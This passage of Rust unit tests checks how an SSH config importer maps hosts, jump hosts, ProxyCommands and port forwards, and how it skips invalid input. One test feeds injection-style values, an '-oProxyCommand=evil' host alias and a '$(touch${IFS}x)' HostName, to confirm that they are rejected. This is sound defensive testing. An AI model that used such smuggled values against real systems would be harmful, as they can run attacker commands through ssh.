            assert_eq!(
                skip(&preview, "*").category,
                ImportSkipCategory::Pattern,
                "Host * is reported, not imported"
            );
        });
    }

    #[test]
    fn host_name_expands_h() {
        in_data_dir(|f| {
            let preview = f.preview(
                "Host a b\n  HostName %h.example.com\n  User u\n  IdentityFile ~/.ssh/id\nHost odd\n  HostName %x\n  User u\n",
            );
            assert_eq!(item(&preview, "a").target, "u@a.example.com:22");
            assert_eq!(item(&preview, "b").target, "u@b.example.com:22");
            assert_eq!(
                skip(&preview, "odd").category,
                ImportSkipCategory::Unsupported
            );
        });
    }

    #[test]
    fn no_identity_file_uses_the_agent_and_says_so() {
        in_data_dir(|f| {
            let preview = f.preview("Host web\n  User deploy\n");
            let web = item(&preview, "web");
            assert_eq!(web.credentials[0].private_key_path, None);
            assert_eq!(web.credentials[0].name, "deploy (agent)");
            assert!(
                web.notes.iter().any(|n| n.contains("SSH agent")),
                "{:?}",
                web.notes
            );

            f.apply_all(&preview);
            let credential = credential_of(stored("web").credential_id.as_deref().unwrap());
            assert_eq!(credential.kind, CredentialKind::any_agent_key());
            assert_eq!(credential.username, "deploy");
        });
    }

    #[test]
    fn no_user_uses_the_login_name_and_says_so() {
        in_data_dir(|f| {
            let preview = f.preview("Host nas\n  HostName 192.168.1.10\n");
            let nas = item(&preview, "nas");
            assert_eq!(nas.target, "localme@192.168.1.10:22");
            assert!(
                nas.notes.iter().any(|n| n.contains("login name")),
                "{:?}",
                nas.notes
            );
        });
    }

    #[test]
    fn no_user_and_no_login_name_is_skipped() {
        in_data_dir(|mut f| {
            f.env.local_user = None;
            let preview = f.preview("Host nas\n");
            let nas = skip(&preview, "nas");
            assert_eq!(nas.category, ImportSkipCategory::Unsupported);
            assert!(nas.reason.contains("no User"), "{}", nas.reason);
            assert!(preview.items.is_empty());
        });
    }

    #[test]
    #[cfg(unix)]
    fn identity_file_tokens_and_paths() {
        in_data_dir(|f| {
            let preview = f.preview(
                "Host a\n  User u\n  IdentityFile %d/.ssh/%h-%r-%p-%n-%u\nHost none-first\n  User u\n  IdentityFile none\n  IdentityFile ~/.ssh/second\nHost many\n  User u\n  IdentityFile ~/.ssh/one\n  IdentityFile ~/.ssh/two\nHost relative\n  User u\n  IdentityFile id_rsa\nHost token\n  User u\n  IdentityFile ~/.ssh/%C\nHost other-home\n  User u\n  IdentityFile ~bob/id\nHost quoted\n  User u\n  IdentityFile \"~/my keys/id\"\n",
            );
            assert_eq!(
                item(&preview, "a").credentials[0]
                    .private_key_path
                    .as_deref(),
                Some(f.key_path(".ssh/a-u-22-a-localme").as_str())
            );
            assert_eq!(
                item(&preview, "none-first").credentials[0]
                    .private_key_path
                    .as_deref(),
                Some(f.key_path(".ssh/second").as_str())
            );
            let many = item(&preview, "many");
            assert_eq!(
                many.credentials[0].private_key_path.as_deref(),
                Some(f.key_path(".ssh/one").as_str())
            );
            assert!(many.notes.iter().any(|n| n.contains("uses the first")));
            assert_eq!(
                item(&preview, "quoted").credentials[0]
                    .private_key_path
                    .as_deref(),
                Some(f.key_path("my keys/id").as_str())
            );
            assert!(skip(&preview, "relative").reason.contains("relative"));
            assert!(skip(&preview, "token").reason.contains("%C"));
            assert!(skip(&preview, "other-home").reason.contains("~user"));
        });
    }

    #[test]
    fn proxy_jump_through_a_resolved_host_becomes_a_jump_connection() {
        in_data_dir(|f| {
            let preview = f.preview(
                "Host target\n  HostName 10.1.0.5\n  User app\n  IdentityFile ~/.ssh/app\n  ProxyJump bastion\nHost bastion\n  HostName jump.example.com\n  Port 2222\n  User ops\n  IdentityFile ~/.ssh/ops\n",
            );
            let target = item(&preview, "target");
            assert_eq!(target.kind, "jump_shell");
            assert_eq!(
                target.target,
                "app@10.1.0.5:22 through ops@jump.example.com:2222"
            );
            let roles: Vec<&str> = target.credentials.iter().map(|c| c.role.as_str()).collect();
            assert_eq!(roles, ["Jump host credential", "Target credential"]);

            f.apply_all(&preview);
            let connection = stored("target");
            assert_eq!(connection.host, "10.1.0.5");
            match &connection.kind {
                ConnectionKind::JumpShell {
                    gateway_host,
                    gateway_port,
                    gateway_credential_id,
                    destination_host,
                    destination_port,
                } => {
                    assert_eq!(gateway_host, "jump.example.com");
                    assert_eq!(*gateway_port, 2222);
                    assert_eq!(destination_host, "10.1.0.5");
                    assert_eq!(*destination_port, 22);
                    assert_eq!(credential_of(gateway_credential_id).username, "ops");
                }
                other => panic!("expected a jump connection, got {other:?}"),
            }
            let target_credential = credential_of(connection.credential_id.as_deref().unwrap());
            assert_eq!(target_credential.username, "app");
            // The jump host is also a host of its own.
            assert_eq!(stored("bastion").kind, ConnectionKind::Direct);
        });
    }

    #[test]
    fn proxy_jump_explicit_parts_win_and_a_literal_host_resolves() {
        in_data_dir(|f| {
            let preview = f.preview(
                "Host a\n  User app\n  ProxyJump root@bastion:2200\nHost bastion\n  Port 9\n  User ops\n  IdentityFile ~/.ssh/ops\nHost b\n  User app\n  ProxyJump ssh://svc@jump.example.com\n",
            );
            assert_eq!(
                item(&preview, "a").target,
                "app@a:22 through root@bastion:2200"
            );
            let b = item(&preview, "b");
            assert_eq!(b.target, "app@b:22 through svc@jump.example.com:22");
            assert!(
                b.notes.iter().any(|n| n.starts_with("Jump host: ")),
                "{:?}",
                b.notes
            );
        });
    }

    #[test]
    fn a_token_in_the_proxy_jump_user_is_refused_as_it_is_in_user() {
        in_data_dir(|f| {
            let preview = f.preview(
                "Host a\n  User app\n  ProxyJump %r@bastion\nHost b\n  User app\n  ProxyJump ssh://%u@bastion:2200\nHost bastion\n  User ops\n",
            );
            assert_eq!(names(&preview), ["bastion"]);
            for (name, token) in [("a", "%r"), ("b", "%u")] {
                let refused = skip(&preview, name);
                assert_eq!(refused.category, ImportSkipCategory::Unsupported);
                assert!(
                    refused.reason.starts_with("Jump host bastion:"),
                    "{}",
                    refused.reason
                );
                assert!(refused.reason.contains(token), "{}", refused.reason);
                assert!(refused.reason.contains("token"), "{}", refused.reason);
            }
        });
    }

    #[test]
    fn proxy_jump_beyond_one_resolvable_hop_is_reported() {
        in_data_dir(|f| {
            let preview = f.preview(
                "Host two\n  User u\n  ProxyJump a,b\nHost chained\n  User u\n  ProxyJump mid\nHost mid\n  User u\n  ProxyJump far\nHost far\n  User u\nHost through-cmd\n  User u\n  ProxyJump cmdhop\nHost cmdhop\n  User u\n  ProxyCommand nc %h %p\nHost selfie\n  User u\n  ProxyJump selfie\nHost bad\n  User u\n  ProxyJump a:b:c:d\nHost badhop\n  User u\n  ProxyJump brokenport\nHost brokenport\n  Port nope\n",
            );
            let two = skip(&preview, "two");
            assert_eq!(two.category, ImportSkipCategory::Unsupported);
            assert!(two.reason.contains("2 hops"), "{}", two.reason);
            assert!(skip(&preview, "chained")
                .reason
                .contains("mid goes through"));
            assert!(skip(&preview, "through-cmd")
                .reason
                .contains("cmdhop goes through"));
            assert!(skip(&preview, "selfie").reason.contains("itself"));
            assert_eq!(skip(&preview, "bad").category, ImportSkipCategory::Invalid);
            let bad_hop = skip(&preview, "badhop");
            assert!(
                bad_hop.reason.starts_with("Jump host brokenport:"),
                "{}",
                bad_hop.reason
            );
            // `mid` itself is one hop and resolvable.
            assert_eq!(item(&preview, "mid").kind, "jump_shell");
        });
    }

    #[test]
    fn proxy_none_overrides_a_default() {
        in_data_dir(|f| {
            let preview = f.preview(
                "Host bastion\n  User ops\n  ProxyJump none\nHost inner\n  User app\nHost *\n  ProxyJump bastion\n",
            );
            assert_eq!(item(&preview, "bastion").kind, "direct");
            assert_eq!(item(&preview, "inner").kind, "jump_shell");
        });
    }

    #[test]
    fn proxy_jump_none_with_a_comment_is_a_host_called_none() {
        in_data_dir(|f| {
            let preview = f.preview("Host a\n  User u\n  ProxyJump none # direct\n");
            assert_ne!(item(&preview, "a").kind, "direct");
        });
    }

    #[test]
    fn proxy_jump_none_gives_way_to_a_later_default_proxy_command() {
        in_data_dir(|f| {
            // `ssh -G bastion` keeps the proxycommand.
            let preview = f.preview(
                "Host bastion\n  User ops\n  ProxyJump none\nHost *\n  ProxyCommand corp-proxy %h %p\n",
            );
            let bastion = item(&preview, "bastion");
            assert_eq!(bastion.kind, "direct");
            assert_eq!(bastion.proxy_command.as_deref(), Some("corp-proxy %h %p"));
        });
    }

    /// What `ssh` does with `${VAR}` differs by option. Each host compared by
    /// hand with `ssh -G` and `ssh -v` on OpenSSH 10.5.
    #[test]
    fn an_environment_variable_is_refused_only_where_ssh_expands_it() {
        in_data_dir(|f| {
            let preview = f.preview(concat!(
                // ssh expands these: `gregx`, `/keys/greg/id`.
                "Host env-user\n  User ${USER}x\n",
                "Host env-open\n  User HOST${\n",
                "Host env-key\n  User u\n  IdentityFile /keys/${USER}/id\n",
                "Host env-jump\n  User u\n  ProxyJump ${USER}@bastion\n",
                // ssh takes these as written.
                "Host bare-user\n  User HOST$\n",
                "Host bare-key\n  User u\n  IdentityFile ~/keys/$USER/id\n",
                // ssh gives it to the shell, and so does SSIX.
                "Host env-command\n  User u\n  ProxyCommand nc ${USER} %h\n",
                // Not expanded by ssh, and no host or port can hold it.
                "Host env-name\n  User u\n  HostName ${USER}.example.com\n",
                "Host env-port\n  User u\n  Port ${PORT}\n",
                // ssh expands it, and no host can hold it.
                "Host env-dest\n  User u\n  LocalForward 8080 ${USER}:80\n",
                "Host bastion\n  User ops\n",
            ));
            for name in ["env-user", "env-open", "env-key", "env-jump"] {
                let refused = skip(&preview, name);
                assert_eq!(refused.category, ImportSkipCategory::Unsupported, "{name}");
                assert!(
                    refused.reason.contains("environment variable"),
                    "{name}: {}",
                    refused.reason
                );
            }
            assert_eq!(item(&preview, "bare-user").credentials[0].username, "HOST$");
            assert_eq!(
                item(&preview, "bare-key").credentials[0]
                    .private_key_path
                    .as_deref(),
                Some(f.key_path("keys/$USER/id").as_str())
            );
            assert_eq!(
                item(&preview, "env-command").proxy_command.as_deref(),
                Some("nc ${USER} %h")
            );
            for name in ["env-name", "env-port"] {
                assert_eq!(skip(&preview, name).category, ImportSkipCategory::Invalid);
            }
            assert_eq!(
                skip(&preview, "env-dest (LocalForward)").category,
                ImportSkipCategory::Invalid
            );
        });
    }

    #[test]
    fn an_include_ssix_cannot_expand_holds_back_every_row() {
        in_data_dir(|f| {
            // `ssh -G web` may find a ProxyJump in the file this names.
            let preview =
                f.preview("Include ${SSIX_TEST_NEVER_SET}/work/ssh.conf\nHost web\n  User u\n");
            assert_all_held_back(&preview);
            assert!(preview
                .notices
                .iter()
                .any(|n| n.message.contains("${SSIX_TEST_NEVER_SET}/work/ssh.conf")));
        });
    }

    #[test]
    fn an_include_with_the_home_token_is_read() {
        in_data_dir(|f| {
            f.home
                .write("work/ssh.conf", "Host db\n  HostName 10.9.8.7\n  User u\n");
            let preview = f.preview("Include %d/work/ssh.conf\nHost web\n  User u\n");
            assert_none_held_back(&preview);
            assert!(preview.notices.is_empty(), "{:?}", preview.notices);
            item(&preview, "db");
        });
    }

    #[test]
    fn a_default_proxy_jump_without_none_makes_the_jump_host_a_loop() {
        in_data_dir(|f| {
            let preview = f.preview(
                "Host bastion\n  User ops\nHost inner\n  User app\nHost *\n  ProxyJump bastion\n",
            );
            assert!(skip(&preview, "bastion").reason.contains("itself"));
            assert!(skip(&preview, "inner").reason.contains("goes through"));
        });
    }

    #[test]
    fn proxy_command_is_kept_when_it_validates() {
        in_data_dir(|f| {
            let preview = f.preview(
                "Host good\n  User u\n  ProxyCommand nc -X connect -x proxy:3128 %h %p\nHost bad-token\n  User u\n  ProxyCommand nc %C\nHost lone\n  User u\n  ProxyCommand nc %\nHost off\n  User u\n  ProxyCommand none\nHost quoted\n  User u\n  ProxyCommand \"unbalanced\n",
            );
            assert_eq!(
                item(&preview, "good").proxy_command.as_deref(),
                Some("nc -X connect -x proxy:3128 %h %p")
            );
            assert_eq!(item(&preview, "off").proxy_command, None);
            let bad = skip(&preview, "bad-token");
            assert_eq!(bad.category, ImportSkipCategory::Unsupported);
            assert!(bad.reason.contains("%C"), "{}", bad.reason);
            assert!(skip(&preview, "lone").reason.contains("lone %"));
            assert_eq!(
                skip(&preview, "quoted").category,
                ImportSkipCategory::Invalid
            );

            f.apply_all(&preview);
            assert_eq!(
                stored("good").proxy_command.as_deref(),
                Some("nc -X connect -x proxy:3128 %h %p")
            );
        });
    }

    #[test]
    fn host_key_alias_is_kept_on_the_server_it_names() {
        in_data_dir(|f| {
            let preview = f.preview(
                "Host web\n  HostName 10.0.0.1\n  User u\n  HostKeyAlias web-key\n  LocalForward 8080 db:1\nHost inner\n  User u\n  HostKeyAlias inner-key\n  ProxyJump bastion\nHost bastion\n  User ops\n  HostKeyAlias bastion-key\nHost spaced\n  User u\n  HostKeyAlias \"a b\"\nHost two\n  User u\n  HostKeyAlias a b\nHost *\n  HostKeyAlias fallback\n",
            );
            assert_eq!(
                skip(&preview, "spaced").category,
                ImportSkipCategory::Invalid
            );
            assert!(skip(&preview, "spaced").reason.contains("~/.ssh/config:15"));
            assert_eq!(skip(&preview, "two").category, ImportSkipCategory::Invalid);
            // The jump host's own alias has no field on a jump connection.
            assert!(
                item(&preview, "inner")
                    .notes
                    .iter()
                    .any(|n| n.contains("bastion-key")),
                "{:?}",
                item(&preview, "inner").notes
            );

            f.apply_all(&preview);
            assert_eq!(stored("web").host_key_alias.as_deref(), Some("web-key"));
            // A forward's SSH server is the host itself.
            assert_eq!(
                stored("web (-L 8080)").host_key_alias.as_deref(),
                Some("web-key")
            );
            assert_eq!(stored("inner").host_key_alias.as_deref(), Some("inner-key"));
            assert_eq!(
                stored("bastion").host_key_alias.as_deref(),
                Some("bastion-key")
            );
        });
    }

    #[test]
    fn a_proxy_command_that_would_refuse_this_host_is_skipped() {
        in_data_dir(|f| {
            let preview = f.preview(
                "Host odd-user\n  HostName s\n  User me+x\n  ProxyCommand nc %r@%h %p\nHost odd+host\n  User u\n  ProxyCommand nc %h %p\nHost odd-unused\n  HostName s\n  User me+x\n  ProxyCommand nc %h %p\nHost odd+literal\n  User u\n  ProxyCommand nc relay 22\n",
            );
            let user = skip(&preview, "odd-user");
            assert_eq!(user.category, ImportSkipCategory::Unsupported);
            assert!(user.reason.contains("me+x"), "{}", user.reason);
            assert!(user.reason.contains("~/.ssh/config:4"), "{}", user.reason);
            assert!(skip(&preview, "odd+host").reason.contains("odd+host"));
            // Only the tokens it uses have to be safe, as when connecting.
            assert_eq!(names(&preview), ["odd-unused", "odd+literal"]);
        });
    }

    #[test]
    fn what_a_preview_offers_with_a_proxy_command_expands_when_connecting() {
        in_data_dir(|f| {
            let preview = f.preview(
                "Host web\n  HostName 10.0.0.1\n  Port 2200\n  User deploy\n  ProxyCommand nc %r@%h %p\n  LocalForward 8080 db:1\n",
            );
            f.apply_all(&preview);
            let direct = stored("web");
            assert_eq!(
                crate::ssh::proxy::expand(
                    direct.proxy_command.as_deref().unwrap(),
                    &direct.host,
                    direct.port,
                    "deploy",
                )
                .unwrap(),
                "nc deploy@10.0.0.1 2200"
            );
            assert!(stored("web (-L 8080)").proxy_command.is_some());
        });
    }

    #[test]
    fn forwards_become_connections_of_their_own() {
        in_data_dir(|f| {
            let preview = f.preview(
                "Host web\n  HostName 10.0.0.1\n  Port 2200\n  User deploy\n  IdentityFile ~/.ssh/id\n  LocalForward 8080 db:5432\n  RemoteForward 9000 localhost:3000\n  DynamicForward 1080\n",
            );
            assert_eq!(
                names(&preview),
                ["web", "web (-L 8080)", "web (-R 9000)", "web (-D 1080)"]
            );
            let local = item(&preview, "web (-L 8080)");
            assert_eq!(local.kind, "port_forward");
            assert_eq!(
                local.target,
                "127.0.0.1:8080 → db:5432 on deploy@10.0.0.1:2200"
            );
            assert_eq!(local.credentials[0].role, "SSH server credential");
            assert_eq!(item(&preview, "web (-R 9000)").kind, "remote_forward");
            assert_eq!(item(&preview, "web (-D 1080)").kind, "dynamic_forward");

            let result = f.apply_all(&preview);
            assert_eq!(result.connections.len(), 4);
            // All four share the host's one credential.
            assert_eq!(result.credentials.len(), 1);

            let web = stored("web");
            let shared = web.credential_id.clone().unwrap();
            let local = stored("web (-L 8080)");
            assert_eq!((local.host.as_str(), local.port), ("db", 5432));
            assert_eq!(local.credential_id, None);
            assert_eq!(
                local.kind,
                ConnectionKind::PortForward {
                    gateway_host: "10.0.0.1".to_string(),
                    gateway_port: 2200,
                    gateway_credential_id: shared.clone(),
                    bind_address: None,
                    local_port: 8080,
                    destination_host: "db".to_string(),
                    destination_port: 5432,
                }
            );
            let remote = stored("web (-R 9000)");
            assert_eq!((remote.host.as_str(), remote.port), ("localhost", 3000));
            assert_eq!(
                remote.kind,
                ConnectionKind::RemoteForward {
                    gateway_host: "10.0.0.1".to_string(),
                    gateway_port: 2200,
                    gateway_credential_id: shared.clone(),
                    remote_port: 9000,
                    destination_host: "localhost".to_string(),
                    destination_port: 3000,
                }
            );
            let dynamic = stored("web (-D 1080)");
            assert_eq!((dynamic.host.as_str(), dynamic.port), ("10.0.0.1", 2200));
            assert_eq!(
                dynamic.kind,
                ConnectionKind::DynamicForward {
                    gateway_host: "10.0.0.1".to_string(),
                    gateway_port: 2200,
                    gateway_credential_id: shared,
                    bind_address: None,
                    local_port: 1080,
                }
            );
        });
    }

    #[test]
    fn a_forward_behind_proxy_jump_is_reported_and_the_host_stays() {
        in_data_dir(|f| {
            let preview = f.preview(
                "Host web\n  User u\n  ProxyJump bastion\n  LocalForward 8080 db:5432\nHost bastion\n  User u\n",
            );
            assert_eq!(item(&preview, "web").kind, "jump_shell");
            let forward = skip(&preview, "web (LocalForward)");
            assert_eq!(forward.category, ImportSkipCategory::Unsupported);
            assert!(forward.reason.contains("ProxyJump"), "{}", forward.reason);
            assert_eq!(forward.source, "~/.ssh/config:4");
        });
    }

    #[test]
    fn forwards_ssix_cannot_represent_are_reported_one_by_one() {
        in_data_dir(|f| {
            let preview = f.preview(
                "Host web\n  User u\n  LocalForward /tmp/sock db:5432\n  LocalForward 1 /tmp/sock\n  RemoteForward 9000\n  LocalForward 2\n  LocalForward nope db:1\n  LocalForward 3 db\n  LocalForward 4 db:0\n  LocalForward 5 :80\n  LocalForward 6 a;b:80\n  DynamicForward 7 8\n  LocalForward 70000 db:1\n  RemoteForward \"9\n  LocalForward 8080 db:5432\n",
            );
            assert_eq!(names(&preview), ["web", "web (-L 8080)"]);
            let local: Vec<&ImportSkip> = preview
                .skipped
                .iter()
                .filter(|s| s.name == "web (LocalForward)")
                .collect();
            assert_eq!(local.len(), 9);
            assert_eq!(local[0].category, ImportSkipCategory::Unsupported);
            assert!(local[0].reason.contains("Unix socket"));
            assert_eq!(local[1].category, ImportSkipCategory::Unsupported);
            assert!(local[2..]
                .iter()
                .all(|s| s.category == ImportSkipCategory::Invalid));
            let remote: Vec<&ImportSkip> = preview
                .skipped
                .iter()
                .filter(|s| s.name == "web (RemoteForward)")
                .collect();
            assert_eq!(remote.len(), 2);
            assert!(remote[0].reason.contains("reverse SOCKS"));
            assert_eq!(remote[0].category, ImportSkipCategory::Unsupported);
            assert_eq!(remote[1].category, ImportSkipCategory::Invalid);
            assert_eq!(
                skip(&preview, "web (DynamicForward)").category,
                ImportSkipCategory::Invalid
            );
        });
    }

    #[test]
    fn a_local_bind_address_is_kept_and_an_open_one_is_noted() {
        in_data_dir(|f| {
            let preview = f.preview(
                "Host web\n  User u\n  IdentityFile ~/.ssh/id\n  LocalForward 127.0.0.1:1 db:1\n  LocalForward *:2 db:2\n  LocalForward [::1]:3 db:3\n  LocalForward 192.168.1.5:4 db:4\n  LocalForward gateway.lan:5 db:5\n  DynamicForward 0.0.0.0:6\n  LocalForward :7 db:7\n",
            );
            let summary = |name: &str| item(&preview, name).target.clone();
            assert!(summary("web (-L 1)").starts_with("127.0.0.1:1 "));
            assert!(summary("web (-L 2)").starts_with("0.0.0.0:2 "));
            assert!(summary("web (-L 3)").starts_with("[::1]:3 "));
            assert!(summary("web (-L 4)").starts_with("192.168.1.5:4 "));
            assert!(summary("web (-L 5)").starts_with("127.0.0.1:5 "));
            assert!(summary("web (-D 6)").starts_with("0.0.0.0:6 (SOCKS)"));
            // Every network for ssh; kept on loopback, and said.
            assert!(summary("web (-L 7)").starts_with("127.0.0.1:7 "));
            assert!(item(&preview, "web (-L 7)")
                .notes
                .iter()
                .any(|n| n.contains("empty bind address")));
            let no_password = |name: &str| {
                item(&preview, name)
                    .notes
                    .iter()
                    .any(|note| note.contains("no password"))
            };
            assert!(no_password("web (-L 2)"));
            assert!(no_password("web (-L 4)"));
            assert!(no_password("web (-D 6)"));
            assert!(!no_password("web (-L 3)"));
            assert!(!item(&preview, "web (-L 1)")
                .notes
                .iter()
                .any(|n| n.contains("bind") || n.contains("Listens")));
            assert!(item(&preview, "web (-L 5)")
                .notes
                .iter()
                .any(|n| n.contains("gateway.lan is dropped")));
        });
    }

    #[test]
    fn only_a_bind_address_worth_knowing_about_is_noted() {
        in_data_dir(|f| {
            let preview = f.preview(
                "Host web\n  User u\n  IdentityFile ~/.ssh/id\n  LocalForward 127.0.0.1:1 db:1\n  LocalForward localhost:2 db:2\n  LocalForward *:3 db:3\n  LocalForward [::1]:4 db:4\n  DynamicForward 0.0.0.0:5\n  RemoteForward 0.0.0.0:6 db:6\n",
            );
            let noted = |name: &str| !item(&preview, name).notes.is_empty();
            assert!(!noted("web (-L 1)"));
            assert!(!noted("web (-L 2)"));
            assert!(noted("web (-L 3)"));
            assert!(!noted("web (-L 4)"));
            assert!(noted("web (-D 5)"));
            assert!(noted("web (-R 6)"));
        });
    }

    #[test]
    fn untrusted_values_are_reported_never_a_panic() {
        in_data_dir(|f| {
            let long = "x".repeat(5000);
            let long_name = "n".repeat(300);
            let text = format!(
                "Host badport\n  Port 99999\nHost notnum\n  Port abc\nHost zero\n  Port 0\nHost twoports\n  Port 22 33\nHost quote\n  Port \"22\nHost longuser\n  User {long}\nHost longkey\n  User u\n  IdentityFile {long}\nHost {long_name}\n  User u\nHost longuser2\n  User {user300}\nHost blank\n  User \"\"\nHost -oProxyCommand=evil\n  User u\nHost shell\n  HostName $(touch${{IFS}}x)\n  User u\nHost pct\n  User %r\nHost fine\n  User u\n  IdentityFile ~/.ssh/id\n",
                user300 = "u".repeat(300),
            );
            let preview = f.preview(&text);
            assert_eq!(names(&preview), ["fine"]);
            for name in [
                "badport",
                "notnum",
                "zero",
                "twoports",
                "quote",
                "longuser",
                "longkey",
                "longuser2",
                "blank",
            ] {
                assert_eq!(
                    skip(&preview, name).category,
                    ImportSkipCategory::Invalid,
                    "{name}"
                );
            }
            assert!(skip(&preview, "badport")
                .reason
                .contains("Port on ~/.ssh/config:2"));
            assert!(skip(&preview, "-oProxyCommand=evil")
                .reason
                .contains("host name"));
            assert!(skip(&preview, "shell").reason.contains("host name"));
            assert_eq!(
                skip(&preview, "pct").category,
                ImportSkipCategory::Unsupported
            );
            // The 300-character name is cut for display.
            let long_entry = preview
                .skipped
                .iter()
                .find(|s| s.name.starts_with("nnn"))
                .unwrap();
            assert!(long_entry.name.chars().count() < 50);
            // The unreadable lines are also listed as notices.
            assert!(preview
                .notices
                .iter()
                .any(|n| n.source == "~/.ssh/config:10"));
        });
    }

    #[test]
    fn arbitrary_configs_never_panic_the_mapping() {
        const PIECES: &[&str] = &[
            "Host ",
            "Match ",
            "HostName ",
            "Port ",
            "User ",
            "IdentityFile ",
            "ProxyJump ",
            "ProxyCommand ",
            "LocalForward ",
            "RemoteForward ",
            "DynamicForward ",
            "\n",
            "\n",
            "\n",
            "\"",
            "'",
            "\\",
            "#",
            "=",
            "*",
            "?",
            "!",
            "%",
            "%h",
            "[",
            "]",
            ":",
            "/",
            "~",
            "~/",
            "@",
            ",",
            " ",
            "\t",
            "é",
            "\u{1F511}",
            "22",
            "web",
            "db",
            "-",
            "none",
            "a:1",
        ];
        let mut state: u64 = 42;
        let mut next = move || {
            state = state
                .wrapping_mul(6364136223846793005)
                .wrapping_add(1442695040888963407);
            (state >> 33) as usize
        };
        let env = ImportEnv {
            home: PathBuf::from("/nonexistent-home"),
            local_user: Some("me".to_string()),
            live_config: PathBuf::from("/nonexistent-home/.ssh/config"),
            store_alias: false,
        };
        let data = AppData::default();
        for _ in 0..300 {
            let mut text = String::new();
            for _ in 0..(next() % 60) {
                text.push_str(PIECES[next() % PIECES.len()]);
            }
            let config = ParsedConfig::parse_text(&text, &env.home);
            let plan = build_plan(&config, &data, &env);
            // Whatever was admitted is unique by name.
            let mut seen = HashSet::new();
            assert!(
                plan.items
                    .iter()
                    .all(|i| seen.insert(i.planned.name.trim().to_string())),
                "{text:?}"
            );
        }
    }

    #[test]
    fn the_preview_reports_match_blocks_and_patterns() {
        in_data_dir(|f| {
            let preview = f.preview(
                "Host web\n  User u\nMatch host web\n  Port 9\nHost *.internal\n  User i\nHost db? !db2\n  User d\n",
            );
            assert_eq!(item(&preview, "web").target, "u@web:22");
            assert_eq!(preview.notices.len(), 1);
            assert!(preview.notices[0].message.contains("Match"));
            assert_eq!(preview.notices[0].source, "~/.ssh/config:3");
            for pattern in ["*.internal", "db?", "!db2"] {
                assert_eq!(
                    skip(&preview, pattern).category,
                    ImportSkipCategory::Pattern
                );
            }
        });
    }

    /// Every row starts unticked and carries the note.
    fn assert_all_held_back(preview: &ImportPreview) {
        assert!(!preview.items.is_empty());
        for row in &preview.items {
            assert!(!row.preselected, "{row:#?}");
            assert!(row.notes.iter().any(|n| n == UNAPPLIED_NOTE), "{row:#?}");
        }
    }

    /// Nothing in the config was left out: rows start ticked, without the note.
    fn assert_none_held_back(preview: &ImportPreview) {
        assert!(!preview.items.is_empty());
        for row in &preview.items {
            assert!(row.preselected, "{row:#?}");
            assert!(!row.notes.iter().any(|n| n == UNAPPLIED_NOTE), "{row:#?}");
        }
    }

    #[test]
    fn a_dropped_match_holds_back_every_row() {
        in_data_dir(|f| {
            // ssh would reach web through the bastion; the import cannot know.
            let text = "Host web\n  User u\n  LocalForward 1 d:1\nHost db\n  User u\nMatch host web\n  ProxyJump bastion\n";
            let preview = f.preview(text);
            assert_eq!(names(&preview), ["web", "web (-L 1)", "db"]);
            assert_all_held_back(&preview);
            assert_eq!(item(&preview, "web").kind, "direct");
            assert_eq!(notices_saying(&preview, "Match block skipped").len(), 1);

            // It can still be chosen, row by row.
            let result = f.apply(vec![item(&preview, "db").key.clone()]).unwrap();
            assert_eq!(result.connections, ["db"]);
        });
    }

    #[test]
    fn an_include_that_was_not_applied_holds_back_every_row() {
        in_data_dir(|f| {
            f.home.write(".ssh/loop", "Include loop\n");
            f.home.write(".ssh/big", &"#".repeat(2 * 1024 * 1024));
            for include in [
                "Include [ab]",
                "Include ~bob/config",
                "Include \"unbalanced",
                "Include ~/.ssh",
                "Include loop",
                "Include big",
            ] {
                let preview = f.preview(&format!("{include}\nHost web\n  User u\n"));
                assert_eq!(names(&preview), ["web"], "{include}");
                assert_all_held_back(&preview);
            }
        });
    }

    #[test]
    fn an_unreadable_host_line_holds_back_every_row() {
        in_data_dir(|f| {
            let preview = f.preview("Host \"web\n  ProxyJump bastion\nHost db\n  User u\n");
            assert_eq!(names(&preview), ["db"]);
            assert_all_held_back(&preview);
        });
    }

    #[test]
    fn an_include_ssh_would_ignore_too_holds_back_nothing() {
        in_data_dir(|f| {
            let preview = f
                .preview("Include /nonexistent/file\nInclude nothing-here/*\nHost web\n  User u\n");
            assert_eq!(preview.notices.len(), 2, "{:#?}", preview.notices);
            assert_none_held_back(&preview);
        });
    }

    #[test]
    fn an_unreadable_option_stays_with_the_host_it_applies_to() {
        in_data_dir(|f| {
            let preview = f.preview("Host bad\n  Port \"1\nHost good\n  User u\n");
            assert_eq!(names(&preview), ["good"]);
            assert_eq!(skip(&preview, "bad").category, ImportSkipCategory::Invalid);
            assert_none_held_back(&preview);
        });
    }

    #[test]
    fn a_config_with_nothing_left_out_starts_ticked() {
        in_data_dir(|f| {
            assert_none_held_back(&f.preview(BASIC));
        });
    }

    #[test]
    fn hosts_inside_includes_are_imported_and_files_are_named() {
        in_data_dir(|f| {
            f.home
                .write(".ssh/conf.d/extra", "Host included\n  User u\n");
            let preview = f.preview("Include conf.d/*\nHost main\n  User u\n");
            assert_eq!(names(&preview), ["included", "main"]);
            assert_eq!(preview.files, ["~/.ssh/config", "~/.ssh/conf.d/extra"]);
            assert_eq!(item(&preview, "included").source, "~/.ssh/conf.d/extra:1");
        });
    }

    #[test]
    fn a_host_only_in_a_conditional_include_is_skipped_with_a_reason() {
        in_data_dir(|f| {
            f.home.write(".ssh/inner", "Host dead\n  User u\n");
            let preview = f.preview("Host live\n  User u\n  Include inner\n");
            let dead = skip(&preview, "dead");
            assert_eq!(dead.category, ImportSkipCategory::Unsupported);
            assert!(dead.reason.contains("No Host block"), "{}", dead.reason);
        });
    }

    #[test]
    fn importing_the_same_file_twice_creates_no_duplicates() {
        in_data_dir(|f| {
            let text = format!(
                "{BASIC}  LocalForward 8080 db:5432\nHost jumped\n  User app\n  ProxyJump web\n"
            );
            let first = f.import(&text);
            assert_eq!(first.connections.len(), 3);
            let before = load_data().unwrap();

            let again = f.preview(&text);
            assert!(again.items.is_empty(), "{:#?}", again.items);
            for name in ["web", "web (-L 8080)", "jumped"] {
                assert_eq!(
                    skip(&again, name).category,
                    ImportSkipCategory::AlreadyImported,
                    "{name}"
                );
            }
            let after = load_data().unwrap();
            assert_eq!(after.connections.len(), before.connections.len());
            assert_eq!(after.credentials.len(), before.credentials.len());
        });
    }

    #[test]
    fn a_key_from_before_the_first_import_is_refused_once_imported() {
        in_data_dir(|f| {
            let preview = f.preview(BASIC);
            f.apply_all(&preview);
            let error = f.apply(vec![preview.items[0].key.clone()]).unwrap_err();
            assert_eq!(error, STALE_PREVIEW);
            assert_eq!(load_data().unwrap().connections.len(), 1);
        });
    }

    #[test]
